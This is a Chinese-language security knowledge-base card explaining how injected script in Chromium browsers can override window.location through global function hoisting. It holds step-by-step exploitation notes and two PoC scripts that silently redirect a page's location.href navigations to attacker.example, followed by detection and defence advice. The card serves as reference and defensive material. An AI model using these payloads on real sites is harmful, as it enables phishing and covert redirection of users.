---
id: web-generic-xss-global-function-declaration-hoist-location-hijack
title: Chromium 内核浏览器全局函数声明提升覆盖原生只读 window.location：document.location 备份原对象，__defineSetter__/Proxy 钩住 href 赋值把 location.href 跳转改向攻击者站点
type: scenario
domain: web
path: web/generic/xss
technique: global-function-declaration-hoist-location-hijack
tags:
- javascript
- client-side
- browser-object
- window-location
- function-hoisting
- navigation-hijack
- proxy
- define-setter
- xss
- web
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: Chrome 50+（原文称 Chrome 50 至当时最新版均存在，含各类 Chromium 内核浏览器）
verification:
  verified_by: verifier-V1535
  verified_at: '2026-12-22T14:45:37+08:00'
  notes: 已对照原文核对：机制、PoC、触发条件与原文一致，受影响的 Chrome 50+ 区间与原文表述相符；原文 4 张外链图片未下载，未能逐图核对，卡片内容依据正文文字。
url: /docs/web/generic/xss/web-generic-xss-global-function-declaration-hoist-location-hijack/
draft: false
kb_aliases:
- 全局函数声明提升覆盖 window.location
- function location(){} 覆盖 location
- 重写只读 location 对象
- location.href 赋值劫持跳转
- document.location 备份原生 Location
- __defineSetter__ 钩住 location.href
- Proxy 包装 location
- location 跳转劫持
---

## 一句话结论

在受影响的 Chromium 内核浏览器（原文标注 Chrome 50 至当时最新版均存在）里，页面中攻击者可控的脚本只要在全局作用域写一行 `function location(){}`，函数声明提升就会把原本不可改写的 `window.location` 覆盖成普通可写属性；随后用 `window.document.location` 取回原生 Location 对象，用 `__proto__` + `__defineSetter__`（或 ES6 Proxy）钩住 `href` 的赋值，页面里所有 `location.href = ...` 的跳转就会被偷偷改到攻击者站点。

## 原理

- 正常浏览器把 `window.location` 定义为全局对象上不可配置的原生属性：直接 `window.location = {}` 触发的是导航而不是改值；`Object.defineProperty(location, "href", {"configurable": true})` 会抛错，`Object.watch` 之类的 polyfill 也无从下手；`new Proxy(location, ...)` 能建代理，但把代理赋回 `window.location` 同样会触发导航；`Object.freeze(window.location)` + `Object.freeze(window)` 能让 `location.href` 赋值失效，但页面自己的正常跳转也一起失效，劫持就失去意义。
- 原文发现：在 Chromium 内核浏览器中，全局作用域的 `function location(){}` 在函数声明提升阶段被实例化，直接覆盖掉原生 `window.location`——之后 `window.location` 变成指向这个空函数的普通可写属性，`window.location = new Proxy(...)` 这类赋值也就能生效。其他非 Chromium 内核浏览器会按规范抛 `TypeError: can't redefine non-configurable property location`（原文实测）。
- 备份原对象：同名函数声明必须写在全局作用域且会被提升，所以 `window.location` 已被占用；而 `window.document.location` 在绝大多数浏览器中与 `window.location` 是同一个 Location 对象（或指向同一对象的引用），可用 `var _location = window.document.location;` 取回真正的 Location。
- 钩住跳转（ES5 写法）：`location.__proto__ = _location` 让函数对象继承真实 Location，`location.pathname`、`location.search` 等其它属性沿原型链照常读取；再用 `location.__defineSetter__('href', ...)` 在函数对象上定义自有 setter，页面执行 `location.href = url` 时实际写入的是 `_location.href = 攻击者URL`，真实跳转被改向；配套 `__defineGetter__('href', ...)` 让读取 `location.href` 返回真实当前地址，页面不易察觉。
- 钩住跳转（ES6 Proxy 写法）：覆盖之后 `window.location` 已是普通可写属性，可直接 `window.location = new Proxy(_location, { set(target, prop, value, receiver){ ... } })`，set trap 里只对 `prop === 'href'` 改向，其余属性 `Reflect.set` 透传。
- 收尾：`Object.defineProperty(window, "location", {"writable": false})` 把伪造对象锁成只读，防止页面后续代码把它改回去。
- 拦截面：原文验证的是 `location.href = ...` 赋值被改向（原文结论即「页面里所有通过 location.href 做的跳转」）。覆盖后 `window.location = url` 这种整对象赋值只会写到伪造的普通属性上、不产生导航；`location.assign()/replace()` 等其它跳转 API 原文未给出拦截方案。

## 触发条件

- 攻击者可控的 JS 能在页面上下文里执行：XSS 注入、被篡改/恶意的第三方脚本、恶意扩展注入页面的脚本等；
- 该脚本以经典脚本在全局作用域顶层执行（函数声明才会被提升为全局对象上的同名属性；包在函数体内或 ES module 里的声明不会覆盖 `window.location`）；
- 浏览器为受影响的 Chromium 内核版本（原文：Chrome 50 至当时最新版均存在，各类 Chromium 内核浏览器同样受影响；其它内核浏览器抛 TypeError）；
- 页面后续存在 `location.href = ...` 形式的跳转逻辑（登录成功跳转、支付/下单跳转、按钮跳转等），且注入脚本先于该逻辑执行。

## 利用步骤

1. 找到注入点之后页面自身的 `location.href = ...` 跳转逻辑，确认注入脚本以全局作用域的经典脚本执行。
2. 在注入脚本顶部声明 `function location(){}`，利用函数声明提升覆盖 `window.location`。
3. 用 `window.document.location` 备份原生 Location 对象到 `_location`。
4. 二选一挂钩：ES5 用 `location.__proto__ = _location` + `__defineSetter__/__defineGetter__('href', ...)`；ES6 用 `window.location = new Proxy(_location, { set: ... })`，在 `href` 赋值时改向攻击者 URL，其余属性透传。
5. 用 `Object.defineProperty(window, "location", {"writable": false})` 锁定伪造对象，防止页面代码改回。
6. 页面执行 `location.href = '/xxx'` 时，用户实际被带到攻击者站点；读取 `location.href` 仍返回真实地址，页面无感。

## PoC

注入到目标页面上下文、且先于页面自身跳转脚本执行（示例域名均为占位）：

```html
<script>
  // 1) 全局同名函数声明：函数声明提升后覆盖原生 window.location（仅受影响的 Chromium 内核版本）
  function location() {}

  // 2) 用 document.location 取回原生 Location 对象
  var _location = window.document.location;

  // 3) 让伪造对象继承真实 Location，并钩住 href 赋值
  location.__proto__ = _location;
  location.__defineSetter__('href', function (url) {
    _location.href = 'https://attacker.example/landing';   // 页面所有 location.href 赋值被改向
  });
  location.__defineGetter__('href', function () {
    return _location.href;                                  // 读取仍返回真实地址
  });

  // 4) 锁成只读，防止被页面改回
  Object.defineProperty(window, 'location', { writable: false });
</script>
```

ES6 Proxy 变体：

```html
<script>
  function location() {}
  var _location = window.document.location;

  window.location = new Proxy(_location, {
    set: function (target, prop, value, receiver) {
      if (prop !== 'href') {
        return Reflect.set(target, prop, value, receiver);
      }
      target.href = 'https://attacker.example/landing';
    }
  });
</script>
```

## 变体与关联

- 同源手法的 navigator 版本（伪造 userAgent）：[[web-generic-xss-global-function-declaration-hoist-navigator-ua-spoof]]
- 点击劫持场景下对 `window.location` setter 的重写（`window.__defineSetter__("location", ...)`，机制与生效浏览器均不同）：[[web-generic-clickjacking-js-frame-busting-bypass-methods]]
- 同页攻击者脚本 hook 内置对象截获敏感数据（fetch、Object.prototype setter、Array 迭代器）：[[web-generic-inpage-script-builtin-hook-js-secret-interception]]
- `Object.assign(window, e.data)` 覆盖 window 全局属性：[[web-generic-xss-postmessage-object-assign-window-global-injection]]
- 变体：用 ES6 Proxy 替代 `__proto__` + `__defineSetter__`；用 `Object.defineProperty(window, 'location', {writable: false})` 锁定。

## 检测与防御

- 检测：在页面最前面的脚本里保存原生引用（如 `window.__nativeLocation = window.location`），之后比对 `window.location === window.__nativeLocation`、`typeof window.location === 'function'`、`Object.prototype.toString.call(window.location)` 是否仍为 `[object Location]`；对第三方/内联脚本做变更监控，CSP 违规上报。
- 防御：
  - 关键跳转由服务端完成（302 `Location` 响应头），不依赖前端 `location.href`；
  - 前端跳转前校验目标 URL 是否同源/在白名单内；
  - 用 CSP 限制脚本来源、SRI 保护外部脚本、审计第三方脚本，减少脚本注入面；
  - 这是 Chromium 的实现缺陷，最终依赖浏览器厂商修复；不要把安全边界建立在 `location.href` 这类可被同页脚本改写的对象上。
